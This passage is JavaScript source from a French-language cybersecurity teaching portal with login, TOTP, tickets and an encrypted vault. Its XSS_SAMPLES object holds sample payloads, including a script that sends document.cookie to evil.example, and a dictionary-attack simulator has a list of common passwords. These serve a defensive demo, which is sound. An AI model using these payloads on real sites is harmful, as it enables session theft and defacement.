        await logEvent('CAPTCHA_FAIL', { user: email, msg: 'Réponse captcha incorrecte' });
        refreshCaptcha('login'); return setMsg(msg, 'Réponse au captcha incorrecte.', 'bad');
      }
    }
    const btn = $('#loginSubmit'); btn.disabled = true; setMsg(msg, 'Vérification en cours (PBKDF2 100 000 itérations, moteur ' + S.engine.lastKdf + ')…', 'warn');
    try {
      const r = await attemptLogin(email, pw);
      await handleLoginResult(r, pw, msg);
    } catch (err) { console.error(err); setMsg(msg, 'Erreur interne : ' + err.message, 'bad'); }
    finally { btn.disabled = false; if (!state.pending) refreshCaptcha('login'); }
  }
  async function handleLoginResult(r, pw, msg) {
    const st = settings();
    switch (r.status) {
      case 'ok': {
        const vk = await S.deriveVaultKey(pw, r.user.vaultSalt);
        if (st.mode.twofa) { state.pending = { user: r.user, vk, tries: 0, exp: Date.now() + 120000 }; setMsg(msg, ''); showMfa(true); }
        else { await logEvent('MFA_BYPASS', { user: r.user.email, msg: 'Connexion sans 2FA (défense désactivée — MODE VULNÉRABLE)' }); await completeLogin(r.user, vk); }
        break;
      }
      case 'fail': setMsg(msg, 'Identifiants invalides.' + (st.mode.bruteforce ? ' Essais restants avant verrouillage : ' + r.remaining + '.' : ' (protection brute-force désactivée)'), 'bad'); break;
      case 'locked': state.lockWatch = { until: r.until || Date.now() + LOCK_MS }; updateLockBox(); setMsg(msg, 'Compte verrouillé 15 minutes. Votre IP ' + state.ip + ' a été ajoutée à la liste noire du SOC.', 'bad'); break;
      case 'banned': setMsg(msg, '⛔ Votre IP ' + state.ip + ' est en liste noire SOC. (Démo : « Nouvelle IP simulée » ou « Purger verrous & bans ».)', 'bad'); break;
      case 'firewall': setMsg(msg, '🧱 Connexion refusée par le pare-feu (ACL) pour l\'IP ' + state.ip + '.', 'bad'); break;
      case 'integrity': setMsg(msg, 'Compte corrompu : intégrité du rôle invalide (alerte envoyée au SOC). Utilisez « Réparer comptes démo ».', 'bad'); break;
      default: setMsg(msg, 'Erreur inconnue.', 'bad');
    }
  }
  async function completeLogin(user, vk) {
    state.pending = null; showMfa(false); $('#loginPassword').value = '';
    await startSession(user, vk);
    toast('Bienvenue ' + user.name + ' (' + user.role + ')', 'ok'); go('dashboard');
  }
  async function onMfaSubmit(e) {
    e.preventDefault();
    const f = e.target, msg = $('#mfaMsg'), p = state.pending;
    if (!p || Date.now() > p.exp) { state.pending = null; showMfa(false); return setMsg($('#loginMsg'), 'Étape 2FA expirée. Reconnectez-vous.', 'warn'); }
    if (!checkCsrf(f)) return;
    if (S.totpVerify(p.user.totpSecret, $('#mfaCode').value)) { await completeLogin(p.user, p.vk); return; }
    p.tries++;
    await logEvent('MFA_FAIL', { user: p.user.email, msg: 'Code TOTP invalide (' + p.tries + '/3)' });
    if (p.tries >= 3) { state.pending = null; showMfa(false); setMsg($('#loginMsg'), 'Trois codes 2FA invalides : authentification annulée.', 'bad'); }
    else setMsg(msg, 'Code invalide (' + p.tries + '/3).', 'bad');
  }

  /* --- Accès rapide jury --- */
  function updateJury() {
    const users = getUsers(); const ad = users.find((u) => u.email === DEMO.admin.email), cl = users.find((u) => u.email === DEMO.client.email);
    const sp = (c) => c.slice(0, 3) + ' ' + c.slice(3);
    $('#juryAdminCode').textContent = ad && ad.totpSecret ? sp(S.totp(ad.totpSecret)) : '––– –––';
    $('#juryClientCode').textContent = cl && cl.totpSecret ? sp(S.totp(cl.totpSecret)) : '––– –––';
    const rem = S.totpRemaining(); $('#juryTime').textContent = rem;
    const bar = $('#juryBar'); bar.classList.toggle('low', rem <= 5); $('i', bar).style.width = (rem / 30 * 100) + '%';
  }
  function fillDemo(def) {
    $('#loginEmail').value = def.email; $('#loginPassword').value = def.password; $('#loginCaptchaA').value = captchas.login ? captchas.login.ans : '';
    toast('Identifiants ' + def.role + ' saisis (captcha résolu). Cliquez sur « Se connecter ».', 'info');
  }
  async function simulateBrute() {
    if (state.bruteRunning) return; state.bruteRunning = true;
    const btn = $('#juryBrute'); btn.disabled = true;
    const email = ($('#loginEmail').value.trim() || DEMO.client.email).toLowerCase();
    const log = $('#bruteLog'); log.innerHTML = '';
    const add = (t, c) => { const d = document.createElement('div'); d.className = c || ''; d.textContent = t; log.appendChild(d); log.scrollTop = log.scrollHeight; };
    add('⚔ Attaque par dictionnaire sur ' + email + ' depuis ' + state.ip + ' (le robot a déjà résolu le captcha) …', 'warn');
    const dict = ['123456', 'password', 'azerty', 'Admin2024!', 'qwerty123', 'letmein', 'P@ssw0rd', 'CIEL2026', 'admin', 'motdepasse'];
    let blocked = false;
    try {
      for (let i = 0; i < 8 && !blocked; i++) {
        const r = await attemptLogin(email, dict[i]);
        add('#' + (i + 1) + '  ' + dict[i].padEnd(12) + ' → ' + ({ fail: 'refusé' + (r.remaining !== undefined ? ' (reste ' + r.remaining + ')' : ''), locked: '⛔ COMPTE VERROUILLÉ + IP BANNIE', banned: '⛔ IP en liste noire', firewall: '🧱 bloqué par pare-feu', ok: 'ACCÈS (!)', integrity: 'compte corrompu' }[r.status] || r.status), r.status === 'fail' ? 'warn' : 'bad');
        if (r.status === 'locked') { state.lockWatch = { until: r.until }; updateLockBox(); }
        if (r.status !== 'fail') blocked = true;
        await sleep(120);
      }
      add(blocked ? '✔ Défense déclenchée : l\'attaque est stoppée. Consultez le SOC (T1110).' : '✖ Aucun blocage : protection brute-force DÉSACTIVÉE (mode vulnérable).', blocked ? 'ok' : 'bad');
    } finally { btn.disabled = false; state.bruteRunning = false; }
  }
  function purgeLocks() {
    const st = settings(); st.blacklist = []; st.ipFails = {}; st.soarFrom = {}; st.revoked = []; saveSettings();
    const users = getUsers(); users.forEach((u) => { u.failed = 0; u.lockUntil = 0; }); saveUsers(users);
    state.lockWatch = null; updateLockBox(); logEvent('ADMIN_ACTION', { user: 'jury-demo', msg: 'Verrous de comptes et liste noire purgés (outil de démonstration)' });
    toast('Verrous et bannissements purgés.', 'ok');
  }

  /* --- Inscription --- */
  function renderRegChecks() {
    const r = S.validatePassword($('#regPassword').value, { email: $('#regEmail').value });
    $('#regChecks').innerHTML = r.checks.map((c) => '<li class="' + (c.ok ? 'ok' : 'ko') + '">' + esc(c.label) + '</li>').join('');
    $('#regEntropy').textContent = 'Entropie : ' + r.entropy + ' bits — ' + r.strength.label;
    const m = $('#regMeter'); m.style.width = Math.min(100, Math.round(r.entropy / 1.2)) + '%'; m.className = 'meter-bar lvl-' + r.strength.level;
  }
  async function onRegisterSubmit(e) {
    e.preventDefault();
    const f = e.target, msg = $('#regMsg'); setMsg(msg, '');
    if (!checkCsrf(f)) return;
    const st = settings();
    if (st.mode.bruteforce) {
      const cap = captchas.register;
      if (Date.now() - cap.t < MIN_HUMAN_MS) { await logEvent('BOT_DETECTED', { msg: 'Inscription soumise en ' + (Date.now() - cap.t) + ' ms' }); refreshCaptcha('register'); return setMsg(msg, 'Comportement automatisé détecté.', 'bad'); }
      if ($('#registerCaptchaA').value.trim() !== cap.ans) { await logEvent('CAPTCHA_FAIL', { msg: 'Captcha d\'inscription incorrect' }); refreshCaptcha('register'); return setMsg(msg, 'Réponse au captcha incorrecte.', 'bad'); }
    }
    const rawName = $('#regName').value, email = $('#regEmail').value.trim().toLowerCase(), pw = $('#regPassword').value;
    if (S.detectXSS(rawName).length) { await logEvent('XSS_ATTEMPT', { user: email, msg: 'Charge XSS dans le champ nom (inscription) : ' + S.escapeHTML(rawName.slice(0, 60)) }); }
    const name = S.cleanInput(rawName, 60).replace(/[^\p{L}\p{N} .'-]/gu, '').trim();
    if (name.length < 2) return setMsg(msg, 'Nom invalide (lettres, chiffres, espaces, . \' - uniquement).', 'bad');
    if (!/^[^\s@<>"']{1,64}@[^\s@<>"']+\.[A-Za-z]{2,}$/.test(email) || email.length > 120) return setMsg(msg, 'Adresse e-mail invalide.', 'bad');
    const pol = S.validatePassword(pw, { email });
    if (!pol.ok) return setMsg(msg, 'Mot de passe non conforme à la politique ANSSI : ' + pol.checks.filter((c) => !c.ok).map((c) => c.label).join(' ; '), 'bad');
    if (pw !== $('#regConfirm').value) return setMsg(msg, 'Les mots de passe ne correspondent pas.', 'bad');
    if (!$('#regConsent').checked) return setMsg(msg, 'Le consentement RGPD explicite est obligatoire.', 'bad');
    const users = getUsers();
    if (users.some((u) => u.email === email)) return setMsg(msg, 'Cette adresse est déjà utilisée.', 'bad');
    setMsg(msg, 'Création du compte (hachage PBKDF2)…', 'warn');
    const u = await buildUser({ email, name, role: 'USER' }, pw, null);
    users.push(u); saveUsers(users);
    await logEvent('REGISTER', { user: email, msg: 'Nouveau compte USER créé (consentement RGPD v1.0 enregistré)' });
    f.reset(); renderRegChecks(); refreshCaptcha('register'); setMsg(msg, '');
    Modal.open({
      title: '✅ Compte créé — configurez la double authentification',
      html: '<p>Ajoutez ce secret dans une application TOTP (FreeOTP, Aegis, Google Authenticator) — type « basé sur le temps », 6 chiffres, 30 s :</p><div class="secret">' + esc(u.totpSecret) + '</div>' +
        '<p class="hint">URI : <span class="mono small">otpauth://totp/CyberPortal:' + esc(email) + '?secret=' + esc(u.totpSecret) + '&amp;issuer=CyberPortal</span></p>' +
        '<p>Code actuel (démonstration) : <span class="totp-code" id="regModalCode" data-secret="' + esc(u.totpSecret) + '"></span></p>',
      actions: [{ label: 'J\'ai noté mon secret', cls: 'btn-primary', onClick: () => { $('#loginEmail').value = email; go('login'); } }]
    });
  }

  /* ------------------------------------------------------------------ */
  /* Bandeaux & puces d'état                                            */
  /* ------------------------------------------------------------------ */
  function updateChips() {
    const env = S.envInfo(), c = $('#chipCrypto');
    c.textContent = env.subtle ? '🔐 WebCrypto natif' : '🔐 Repli JS (subtle indisponible)'; c.className = 'chip ' + (env.subtle ? 'ok' : 'warn');
    c.title = 'secureContext=' + env.secureContext + ' — protocole ' + env.protocol;
    const t = $('#chipTls');
    if (location.protocol === 'https:') { t.textContent = '🔒 HTTPS'; t.className = 'chip ok'; }
    else if (location.protocol === 'file:') { t.textContent = '📁 file:// local'; t.className = 'chip warn'; }
    else { t.textContent = '⚠ HTTP non chiffré'; t.className = 'chip bad'; }
  }
  function updateBanners() {
    const m = settings().mode, off = [];
    if (!m.xss) off.push('Anti-XSS'); if (!m.bruteforce) off.push('Anti brute-force / captcha'); if (!m.magicbytes) off.push('Magic Bytes / entropie'); if (!m.twofa) off.push('2FA');
    $('#vulnBanner').classList.toggle('hidden', !off.length); $('#vulnList').textContent = off.join(' • ');
  }
  async function checkTransport() {
    const b = $('#httpsBanner');
    if (location.protocol === 'http:') {
      const local = /^(localhost|127\.|\[::1\])/.test(location.hostname);
      b.textContent = local ? '⚠ Portail servi en HTTP (localhost) : acceptable en développement uniquement.' : '🚨 DOWNGRADE : le portail est servi en HTTP non chiffré — mots de passe et jetons exposés à l\'interception (MITM). Utilisez HTTPS.';
      b.classList.remove('hidden');
      if (!sess.get('cp_https_logged')) { sess.set('cp_https_logged', '1'); await logEvent('HTTPS_DOWNGRADE', { user: 'system', sev: local ? 'MEDIUM' : 'CRITICAL', msg: 'Portail exécuté sur un canal non chiffré (' + location.host + ')' }); }
    } else if (location.protocol === 'file:') {
      b.textContent = 'ℹ Ouverture locale (file://) : fonctionnement garanti grâce au mode de repli ; déployez sur GitHub Pages pour HTTPS + WebCrypto complet.'; b.classList.remove('hidden');
    }
  }

  /* ------------------------------------------------------------------ */
  /* Routage                                                            */
  /* ------------------------------------------------------------------ */
  const ROUTES = { login: { pub: 1 }, register: { pub: 1 }, dashboard: {}, tickets: {}, vault: {}, tools: {}, rgpd: {}, soc: { role: 'ADMIN' }, admin: { role: 'ADMIN' } };
  const NAV = [
    { r: 'dashboard', i: '🏠', l: 'Tableau de bord' }, { r: 'tickets', i: '🎫', l: 'Tickets d\'incident' }, { r: 'vault', i: '🗄️', l: 'Coffre-fort chiffré' },
    { r: 'tools', i: '🧰', l: 'Outils Réseau & Cyber' }, { r: 'rgpd', i: '⚖️', l: 'Conformité RGPD / NIS2' },
    { sep: 'Espace administrateur', admin: 1 }, { r: 'soc', i: '🛡️', l: 'SOC / SIEM / SOAR', admin: 1 }, { r: 'admin', i: '⚙️', l: 'Administration & pare-feu', admin: 1 }
  ];
  function go(r) { if (location.hash === '#/' + r) navigate(); else location.hash = '#/' + r; }
  function showView(name) { $$('.view').forEach((v) => { v.hidden = v.id !== 'view-' + name; }); }
  function updateShell() {
    const s = state.session;
    $('#sidebar').classList.toggle('hidden', !s); $('#userBadge').classList.toggle('hidden', !s); $('#btnLogout').classList.toggle('hidden', !s); $('#sessionTimer').classList.toggle('hidden', !s);
    if (s) {
      $('#userBadge').innerHTML = esc(s.user.name) + '<span class="role">' + esc(s.payload.role) + '</span>';
      $('#sidebar').innerHTML = NAV.filter((n) => !n.admin || s.payload.role === 'ADMIN').map((n) => n.sep ? '<div class="nav-sep">' + esc(n.sep) + '</div>' : '<a href="#/' + n.r + '" data-nav="' + n.r + '" class="' + (state.route === n.r ? 'active' : '') + '"><span>' + n.i + '</span>' + esc(n.l) + '</a>').join('');
    }
  }
  async function navigate() {
    let r = (location.hash || '').replace(/^#\/?/, '') || 'login';
    if (!ROUTES[r]) r = 'login';
    const def = ROUTES[r];
    if (!def.pub) {
      if (!state.session) { if (location.hash !== '#/login') location.hash = '#/login'; else { state.route = 'login'; renderLogin(); } return; }
      if (!(await validateSession())) return;
      if (def.role && state.session.payload.role !== def.role) {
        await logEvent('ACCESS_DENIED', { msg: 'Accès à #/' + r + ' refusé (rôle ' + state.session.payload.role + ', requis ' + def.role + ') — élévation de privilèges' });
        toast('⛔ Accès refusé : cette page est réservée aux administrateurs.', 'bad'); go('dashboard'); return;
      }
    } else if (state.session) { go('dashboard'); return; }
    state.route = r; updateShell(); showView(r);
    ({ login: renderLogin, register: renderRegister, dashboard: renderDashboard, tickets: renderTickets, vault: renderVault, tools: () => {}, rgpd: renderRgpd, soc: renderSoc, admin: renderAdmin })[r]();
    window.scrollTo(0, 0);
  }

  /* ------------------------------------------------------------------ */
  /* Vues : connexion / inscription                                     */
  /* ------------------------------------------------------------------ */
  function renderLogin() {
    if (state.flash) { setMsg($('#loginMsg'), state.flash, 'warn'); state.flash = null; } else setMsg($('#loginMsg'), '');
    showMfa(false); state.pending = null; refreshCaptcha('login'); updateLockBox(); updateJury();
    $('#juryInfo').textContent = 'Moteur : ' + S.envInfo().engine + ' • Stockage : ' + (Store.persistent ? 'localStorage' : 'mémoire (non persistant)') + ' • IP simulée : ' + state.ip;
  }
  function renderRegister() { refreshCaptcha('register'); renderRegChecks(); setMsg($('#regMsg'), ''); }

  /* ------------------------------------------------------------------ */
  /* Tableau de bord                                                    */
  /* ------------------------------------------------------------------ */
  function renderDashboard() {
    const s = state.session, st = settings(), admin = s.payload.role === 'ADMIN';
    const me = getUsers().find((u) => u.id === s.user.id); state.mySecret = me ? me.totpSecret : null;
    const tk = listTickets(), files = listFiles();
    const open = tk.filter((t) => t.status !== 'Résolu').length;
    const m = st.mode;
    const score = [['Mot de passe haché PBKDF2 (sel 16 o, 100 000 it.)', true], ['Double authentification TOTP', m.twofa], ['Coffre-fort AES-GCM 256 bits', S.hasSubtle ? true : 'warn'], ['Jeton de session signé HMAC-SHA256', true], ['Verrouillage d\'écran à 10 min', true], ['Protection XSS / CSRF', m.xss]];
    const logs = getLogs(), day = Date.now() - 86400000;
    const crit = logs.filter((l) => l.severity === 'CRITICAL' && Date.parse(l.ts) > day).length;
    $('#dashContent').innerHTML =
      '<h2 class="view-title">👋 Bonjour ' + esc(s.user.name) + ' <span class="chip">' + esc(s.payload.role) + '</span></h2>' +
      '<div class="kpi-row"><div class="kpi"><b>' + open + '</b><span>tickets ouverts</span></div><div class="kpi"><b>' + files.length + '</b><span>fichiers chiffrés</span></div>' +
      (admin ? '<div class="kpi ' + (crit ? 'crit' : 'good') + '"><b>' + crit + '</b><span>alertes CRITICAL (24 h)</span></div><div class="kpi"><b>' + st.blacklist.length + '</b><span>IP en liste noire</span></div>' : '<div class="kpi good"><b>' + Math.max(0, 6 - score.filter((x) => x[1] !== true).length) + '/6</b><span>contrôles de sécurité actifs</span></div>') + '</div>' +
      '<div class="grid cols-2"><div class="card"><h3>🔑 Mon authentificateur TOTP</h3><p class="hint">Secret Base32 (RFC 6238) — à ne jamais partager.</p>' +
      '<div class="secret" id="dashSecret">••••••••••••••••••••••••</div><div class="btn-row"><button class="btn btn-sm" type="button" data-act="reveal">👁 Afficher le secret</button></div>' +
      '<p style="margin-top:12px">Code courant : <span class="totp-code" id="dashCode">––– –––</span></p><div class="progress" id="dashBar"><i style="width:100%"></i></div></div>' +
      '<div class="card"><h3>🛡️ Posture de sécurité du compte</h3><ul class="sec-list">' + score.map((x) => '<li><span>' + esc(x[0]) + '</span>' + (x[1] === true ? '<span class="pill pill-ok">ACTIF</span>' : (x[1] === 'warn' ? '<span class="pill pill-warn">REPLI JS</span>' : '<span class="pill pill-bad">DÉSACTIVÉ</span>')) + '</li>').join('') + '</ul></div></div>' +
      '<div class="card"><h3>🔎 Session</h3><div class="grid cols-3"><div><span class="hint">IP source simulée</span><br><b class="mono">' + esc(s.payload.ip) + '</b></div><div><span class="hint">Identifiant de session (jti)</span><br><b class="mono">' + esc(s.payload.jti) + '</b></div><div><span class="hint">Jeton valide jusqu\'à</span><br><b>' + esc(fmtDT(new Date(s.payload.exp).toISOString())) + '</b></div></div>' +
      '<p class="hint">Jeton signé HMAC-SHA256 : <span class="mono small">' + esc(s.token.slice(0, 40)) + '…</span></p></div>' +
      (admin ? '<div class="btn-row"><a class="btn btn-primary" href="#/soc">🛡️ Ouvrir le SOC</a><a class="btn" href="#/admin">⚙️ Administration</a></div>' : '<div class="btn-row"><a class="btn btn-primary" href="#/tickets">🎫 Déclarer un incident</a><a class="btn" href="#/vault">🗄️ Mon coffre-fort</a></div>');
    tick();
  }

  /* ------------------------------------------------------------------ */
  /* Tickets (signés ECDSA / HMAC)                                      */
  /* ------------------------------------------------------------------ */
  const getTickets = () => { const t = Store.get('cp_tickets', []); return Array.isArray(t) ? t : []; };
  function listTickets() {
    const s = state.session; if (!s) return [];
    return getTickets().filter((t) => s.payload.role === 'ADMIN' || t.ownerId === s.user.id);   // RBAC appliqué à la donnée
  }
  const userHTML = (str) => (settings().mode.xss ? S.sanitizeHTML(str) : String(str));   // sortie : sanitisée (sécurisé) ou brute (vulnérable)
  const SEV_CLASS = { Faible: 'low', Moyenne: 'medium', Haute: 'high', Critique: 'critical' };

  async function onTicketSubmit(e) {
    e.preventDefault();
    const f = e.target, msg = $('#tkMsg'); setMsg(msg, '');
    if (!checkCsrf(f)) return;
    if (!(await validateSession())) return;
    const st = settings();
    const rawTitle = S.cleanInput($('#tkTitle').value, 100), rawDesc = S.cleanInput($('#tkDesc').value, 1000);
    if (rawTitle.length < 3 || rawDesc.length < 5) return setMsg(msg, 'Titre (3+) et description (5+ caractères) requis.', 'bad');
    const category = $('#tkCategory').value, severity = $('#tkSeverity').value;
    if (!SEV_CLASS[severity]) return setMsg(msg, 'Criticité invalide.', 'bad');
    let hits = S.detectXSS(rawTitle + ' ' + rawDesc), sev;
    if (!hits.length && /<\s*[a-z!\/]/i.test(rawTitle + rawDesc)) { hits = ['balise HTML']; sev = 'MEDIUM'; }
    if (hits.length) {
      await logEvent('XSS_ATTEMPT', { sev, msg: (st.mode.xss ? 'BLOQUÉ/NEUTRALISÉ' : 'ACCEPTÉ (défense off)') + ' — motifs : ' + hits.join(', ') + ' — extrait : ' + S.escapeHTML(rawTitle + ' | ' + rawDesc).slice(0, 110) });
    }
    const list = getTickets();
    const num = list.reduce((m, t) => Math.max(m, parseInt(String(t.id).replace(/\D/g, ''), 10) || 0), 0) + 1;
    const t = {
      id: 'TCK-' + String(num).padStart(4, '0'),
      title: st.mode.xss ? S.escapeHTML(rawTitle) : rawTitle, desc: st.mode.xss ? S.escapeHTML(rawDesc) : rawDesc,   // encodage à l'entrée (secure)
      severity, category, owner: state.session.user.email, ownerId: state.session.user.id, status: 'Ouvert', created: new Date().toISOString()
    };
    t.sig = await S.sign(state.keys, ticketCanon(t));
    list.push(t);
    try { Store.set('cp_tickets', list); } catch (err) { return setMsg(msg, 'Stockage saturé.', 'bad'); }
    await logEvent('TICKET_CREATE', { msg: t.id + ' créé et signé (' + t.sig.alg + ')' });
    f.reset();
    if (hits.length && st.mode.xss) toast('🛡️ Charge XSS neutralisée : le texte est stocké encodé et affiché inerte.', 'warn', 7000);
    else toast('Ticket ' + t.id + ' créé et signé numériquement.', 'ok');
    renderTickets();
  }
  function ticketCard(t, admin) {
    return '<article class="ticket s-' + (SEV_CLASS[t.severity] || 'medium') + '" data-id="' + esc(t.id) + '"><header><span class="mono small">' + esc(t.id) + '</span><span class="pill pill-info">' + esc(t.category) + '</span>' +
      '<span class="pill ' + (t.status === 'Résolu' ? 'pill-ok' : (t.status === 'En cours' ? 'pill-warn' : 'pill-bad')) + '">' + esc(t.status) + '</span><span class="sig-badge" data-sig>⏳ vérification…</span></header>' +
      '<div class="t-title">' + userHTML(t.title) + '</div><div class="t-desc">' + userHTML(t.desc) + '</div>' +
      '<div class="t-meta"><span>Criticité : <b>' + esc(t.severity) + '</b></span><span>Auteur : ' + esc(t.owner) + '</span><span>' + esc(fmtDT(t.created)) + '</span><span class="mono" title="' + esc(t.sig ? t.sig.sig : '') + '">sig ' + esc(t.sig ? t.sig.alg : '—') + '</span></div>' +
      '<div class="t-actions"><button class="btn btn-sm" type="button" data-act="verify" data-id="' + esc(t.id) + '">🔏 Vérifier la signature</button>' +
      (admin ? '<select data-act="status" data-id="' + esc(t.id) + '" aria-label="Statut">' + ['Ouvert', 'En cours', 'Résolu'].map((s) => '<option' + (s === t.status ? ' selected' : '') + '>' + s + '</option>').join('') + '</select><button class="btn btn-sm btn-danger" type="button" data-act="tamper" data-id="' + esc(t.id) + '">🧪 Altérer (démo)</button><button class="btn btn-sm" type="button" data-act="delete" data-id="' + esc(t.id) + '">🗑</button>' : '') + '</div></article>';
  }
  async function verifyBadges() {
    const all = getTickets();
    for (const el of $$('#ticketList .ticket')) {
      const t = all.find((x) => x.id === el.getAttribute('data-id')); const b = $('[data-sig]', el); if (!t || !b) continue;
      const ok = await S.verify(state.keys, ticketCanon(t), t.sig);
      b.textContent = ok ? '✔ signature valide' : '✖ ALTÉRÉ — signature invalide'; b.className = 'sig-badge pill ' + (ok ? 'pill-ok' : 'pill-bad');
      if (!ok && !state.tamperSeen.has(t.id)) { state.tamperSeen.add(t.id); logEvent('TICKET_TAMPER', { msg: 'Signature invalide sur ' + t.id + ' : contenu modifié après signature (non-répudiation rompue)' }); }
    }
  }
  function renderTickets() {
    const admin = role() === 'ADMIN'; const f = $('#tkFilter').value;
    let list = listTickets().slice().reverse(); if (f) list = list.filter((t) => t.status === f);
    $('#ticketList').innerHTML = list.length ? list.map((t) => ticketCard(t, admin)).join('') : '<p class="hint">Aucun ticket.</p>';
    $('#tkListTitle').textContent = admin ? 'Tous les tickets (vue SOC)' : 'Mes tickets';
    verifyBadges();
    if (!settings().mode.xss) simulateXssExecution(list);
  }
  /** En mode vulnérable : montre ce qu'un XSS stocké ferait (la CSP du navigateur bloque l'exécution réelle). */
  function simulateXssExecution(list) {
    const t = list.find((x) => S.detectXSS(x.title + ' ' + x.desc).length && !state.xssSeen.has(x.id));
    if (!t) return; state.xssSeen.add(t.id);
    logEvent('XSS_EXECUTED', { msg: 'XSS stocké rendu sans sanitisation dans ' + t.id + ' (vol de jeton possible). La CSP bloque l\'exécution inline réelle : défense en profondeur.' });
    Modal.open({
      title: '💥 JavaScript alert() — XSS stocké exécuté (simulation)', danger: true, extra: 'fake-alert',
      html: '<p>Dans ce mode vulnérable, la charge de <b>' + esc(t.id) + '</b> a été injectée telle quelle dans le DOM.</p><p>Un vrai attaquant exfiltrerait ici : <span class="mono small">' + esc(state.session.token.slice(0, 32)) + '…</span></p><p class="hint">Note : la politique CSP <span class="mono">script-src \'self\'</span> empêche l\'exécution réelle des gestionnaires inline — l\'événement CSP est consigné dans le SIEM.</p>',
      actions: [{ label: 'OK', cls: 'btn-primary' }]
    });
  }
  async function ticketAction(act, id, el) {
    if (!(await validateSession())) return;
    const list = getTickets(), t = list.find((x) => x.id === id); if (!t) return;
    if (act === 'verify') {
      const ok = await S.verify(state.keys, ticketCanon(t), t.sig);
      Modal.open({ title: 'Vérification de signature — ' + t.id, danger: !ok, html: '<p>Algorithme : <b>' + esc(t.sig.alg) + '</b></p><p class="hint">Signature : <span class="mono small">' + esc(t.sig.sig.slice(0, 80)) + '…</span></p><div class="alert ' + (ok ? 'alert-ok' : 'alert-bad') + '">' + (ok ? '✔ Intègre et authentique : le ticket n\'a pas été modifié depuis sa signature (non-répudiation).' : '✖ SIGNATURE INVALIDE : le contenu a été altéré.') + '</div>', actions: [{ label: 'Fermer', cls: 'btn-primary' }] });
      return;
    }
    if (!requireRole('ADMIN')) return;
    if (act === 'status') { t.status = el.value; Store.set('cp_tickets', list); await logEvent('TICKET_UPDATE', { msg: t.id + ' → ' + t.status }); renderTickets(); }
    else if (act === 'tamper') { t.desc = t.desc + ' [MODIFIÉ PAR ATTAQUANT]'; Store.set('cp_tickets', list); toast('Contenu modifié dans localStorage SANS re-signer (simulation d\'attaque).', 'warn'); renderTickets(); }
    else if (act === 'delete') { Store.set('cp_tickets', list.filter((x) => x.id !== id)); await logEvent('TICKET_UPDATE', { msg: t.id + ' supprimé' }); renderTickets(); }
  }
  function exportTickets(fmt) {
    const l = listTickets();
    if (fmt === 'json') download('tickets.json', 'application/json', JSON.stringify(l, null, 2));
    else download('tickets.csv', 'text/csv;charset=utf-8', '\ufeff' + 'id,titre,categorie,criticite,statut,auteur,date,signature_alg\n' + l.map((t) => [t.id, t.title, t.category, t.severity, t.status, t.owner, t.created, t.sig.alg].map(S.csvCell).join(',')).join('\n'));
  }
  const XSS_SAMPLES = {
    img: ['Test XSS image', '<img src=x onerror="alert(\'XSS stocké : \'+document.cookie)">'],
    script: ['Test XSS script', '<script>fetch("https://evil.example/steal?c="+document.cookie)</script>'],
    deface: ['Test défacement HTML', '<h1 style="color:red;font-size:34px">☠ SITE DÉFIGURÉ ☠</h1><b>Appelez le +33 6 66 66 66 66</b>'],
    svg: ['Test XSS svg', '<svg onload=alert(document.domain)>']
  };

  /* ------------------------------------------------------------------ */
  /* Coffre-fort                                                        */
  /* ------------------------------------------------------------------ */
  const getVault = () => { const v = Store.get('cp_vault', []); return Array.isArray(v) ? v : []; };
  function listFiles() { const s = state.session; if (!s) return []; return getVault().filter((f) => s.payload.role === 'ADMIN' || f.ownerId === s.user.id); }
  function renderInspect(rep, outcome, cls) {
    const pct = Math.min(100, rep.entropy / 8 * 100);
    $('#inspectOut').innerHTML = '<div class="inspect ' + cls + '"><h4>Rapport d\'inspection</h4>' +
      '<p><b>' + esc(rep.filename) + '</b> — ' + fmtSize(rep.size) + ' — extension déclarée : <span class="mono">.' + esc(rep.ext || '?') + '</span></p>' +
      '<p>En-tête (16 premiers octets) : <span class="hexdump">' + esc(rep.headerHex || '(vide)') + '</span></p>' +
      '<p>Type détecté par signature : <b>' + esc(rep.detectedType) + '</b></p>' +
      '<p>Entropie de Shannon : <b>' + rep.entropy + '</b> / 8 bits par octet</p><div class="meter"><div class="meter-bar lvl-' + (rep.entropy > 7.2 ? 0 : (rep.entropy > 6 ? 2 : 4)) + '" style="width:' + pct + '%"></div></div>' +
      (rep.findings.length ? '<ul class="checks">' + rep.findings.map((f) => '<li class="ko">' + sevBadge(f.sev) + ' ' + esc(f.msg) + '</li>').join('') + '</ul>' : '<p class="alert alert-ok">Aucune anomalie détectée.</p>') +
      '<div class="alert ' + (cls === 'okay' ? 'alert-ok' : 'alert-bad') + '"><b>' + esc(outcome) + '</b></div></div>';
  }
  async function handleUpload(file) {
    if (!(await validateSession())) return;
    if (!state.vaultKey) return toast('Clé du coffre indisponible : reconnectez-vous.', 'bad');
    if (!file) return toast('Sélectionnez un fichier.', 'warn');
    if (file.size > MAX_FILE) return toast('Fichier trop volumineux (max ' + fmtSize(MAX_FILE) + ' — quota localStorage).', 'bad');
    const st = settings(); const bytes = new Uint8Array(await file.arrayBuffer());
    const rep = S.inspectFile(bytes, file.name);
    let suspicious = false;
    if (rep.verdict === 'BLOCK') {
      if (st.mode.magicbytes) {
        const ev = rep.flags.highEntropy ? 'FILE_HIGH_ENTROPY' : 'FILE_BLOCKED_MAGIC';
        await logEvent(ev, { msg: 'Fichier « ' + file.name.slice(0, 60) + ' » REFUSÉ : ' + rep.findings.map((f) => f.msg).join(' | ').slice(0, 200) + ' [en-tête ' + rep.headerHex.slice(0, 11) + ']' });
        renderInspect(rep, '⛔ FICHIER BLOQUÉ — non stocké, incident consigné dans le SIEM.', 'block');
        return toast('Fichier bloqué par l\'inspection approfondie.', 'bad');
      }
      suspicious = true;
      await logEvent('FILE_UNSAFE_ACCEPTED', { msg: 'Fichier suspect « ' + file.name.slice(0, 60) + ' » ACCEPTÉ (inspection désactivée — MODE VULNÉRABLE)' });
    }
    const sha = await S.sha256Hex(bytes);
    const encd = await S.encrypt(state.vaultKey, bytes);
    const id = 'f_' + S.U.toHex(S.U.random(6));
    try { Store.set('cp_vf_' + id, encd); }
    catch (err) { return toast('Stockage local saturé : supprimez des fichiers.', 'bad'); }
    const meta = getVault();
    const m = { id, ownerId: state.session.user.id, owner: state.session.user.email, name: S.cleanInput(rep.filename, 100), size: bytes.length, type: rep.detectedType, sha256: sha, alg: encd.alg, created: new Date().toISOString(), quarantined: false, suspicious };
    meta.push(m); Store.set('cp_vault', meta);
    await logEvent('FILE_UPLOAD', { msg: 'Fichier chiffré (' + encd.alg + ') : ' + m.name + ' — SHA-256 ' + sha.slice(0, 16) + '…' });
